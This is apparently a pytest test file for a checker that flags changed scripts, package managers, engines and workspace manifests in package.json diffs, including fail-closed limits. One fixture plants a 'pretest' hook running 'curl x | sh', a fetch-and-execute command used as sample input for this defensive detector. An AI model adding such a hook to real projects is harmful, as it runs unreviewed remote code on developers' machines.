import json
import threading
from pathlib import Path
from typing import Any

import pytest

from ddra.security.reasons import Reason
from ddra.security.scripts_check import check, check_workspaces

BASE: dict[str, Any] = {
    "name": "app",
    "scripts": {"test": "node --test", "lint": "eslint ."},
    "engines": {"node": ">=20"},
    "packageManager": "npm@11.0.0",
    "dependencies": {"glob": "^9.0.0"},
}


def pkg(**changes: Any) -> bytes:
    return json.dumps({**BASE, **changes}).encode()


def codes(head: bytes, base: bytes | None = None) -> list[Reason]:
    return [f.code for f in check(pkg() if base is None else base, head)]


def test_dependency_bump_only_is_clean() -> None:
    assert codes(pkg(dependencies={"glob": "^10.0.0"})) == []


def test_key_order_does_not_matter() -> None:
    assert codes(pkg(scripts={"lint": "eslint .", "test": "node --test"})) == []


def test_changed_scripts_are_flagged() -> None:
    found = check(pkg(), pkg(scripts={"test": "exit 0", "lint": "eslint ."}))
    assert [f.code for f in found] == [Reason.SCRIPTS_CHANGED]
    assert "test" in found[0].detail


def test_added_pretest_is_flagged() -> None:
    assert codes(pkg(scripts={**BASE["scripts"], "pretest": "curl x | sh"})) == [Reason.SCRIPTS_CHANGED]


def test_package_manager_and_engines_are_flagged() -> None:
    head = pkg(packageManager="yarn@4.0.0", engines={"node": ">=18"})
    assert codes(head) == [Reason.PACKAGE_MANAGER_CHANGED, Reason.ENGINES_CHANGED]


def test_malformed_package_json_is_a_finding() -> None:
    assert codes(b"{") == [Reason.PACKAGE_JSON_MALFORMED]
    assert codes(pkg(), base=b'"string"') == [Reason.PACKAGE_JSON_MALFORMED]


@pytest.mark.parametrize("field", ["jest", "mocha", "ava", "overrides", "type", "exports", "main"])
def test_embedded_test_config_and_resolution_fields_are_watched(field: str) -> None:
    base = json.dumps({"name": "x", "dependencies": {"a": "1"}}).encode()
    head = json.dumps({"name": "x", "dependencies": {"a": "1"}, field: {"changed": True}}).encode()
    assert codes(head, base) == [Reason.SCRIPTS_CHANGED]


def test_dependency_bump_alone_is_clean() -> None:
    base = json.dumps({"name": "x", "dependencies": {"a": "1"}}).encode()
    assert codes(json.dumps({"name": "x", "dependencies": {"a": "2"}}).encode(), base) == []


def test_workspace_package_scripts_are_watched(tmp_path: Path) -> None:
    base, head = tmp_path / "base", tmp_path / "head"
    for root, script in ((base, "jest"), (head, "exit 0")):
        (root / "packages/a").mkdir(parents=True)
        (root / "node_modules/b").mkdir(parents=True)
        (root / "package.json").write_text("{}")
        (root / "packages/a/package.json").write_text(json.dumps({"scripts": {"test": script}}))
        (root / "node_modules/b/package.json").write_text(json.dumps({"scripts": {"x": script}}))
    found = check_workspaces(base, head)
    assert [(f.code, f.path) for f in found] == [(Reason.SCRIPTS_CHANGED, "packages/a/package.json")]


def test_more_nested_manifests_than_the_cap_fail_closed(tmp_path: Path) -> None:
    # L3: past the cap the check used to stop silently, so a changed manifest sorted after 200 others passed.
    from ddra.security.scripts_check import MAX_WORKSPACE_MANIFESTS

    base, head = tmp_path / "base", tmp_path / "head"
    for root in (base, head):
        for i in range(MAX_WORKSPACE_MANIFESTS + 1):
            (root / "aaa" / f"{i:03}").mkdir(parents=True)
            (root / "aaa" / f"{i:03}" / "package.json").write_bytes(pkg())
    assert [f.code for f in check_workspaces(base, head)] == [Reason.WORKSPACE_SCAN_INCOMPLETE]


@pytest.mark.parametrize("depth", [900, 3_000, 20_000, 200_000])
@pytest.mark.parametrize("both", [True, False])
def test_a_package_json_nested_too_deep_is_a_finding_not_a_crash(depth: int, both: bool) -> None:
    """In a thread with a small stack, as the service's workers have: how deep Python reads depends on it."""
    deep = b'{"scripts": ' + b"[" * depth + b"%d" + b"]" * depth + b"}"
    found: list[list[Reason]] = []
    before = threading.stack_size(256 * 1024)
    try:
        worker = threading.Thread(target=lambda: found.append(codes(deep % 1, deep % 2 if both else None)))
        worker.start()
    finally:
        threading.stack_size(before)
    worker.join()
    assert found
    assert found[0]
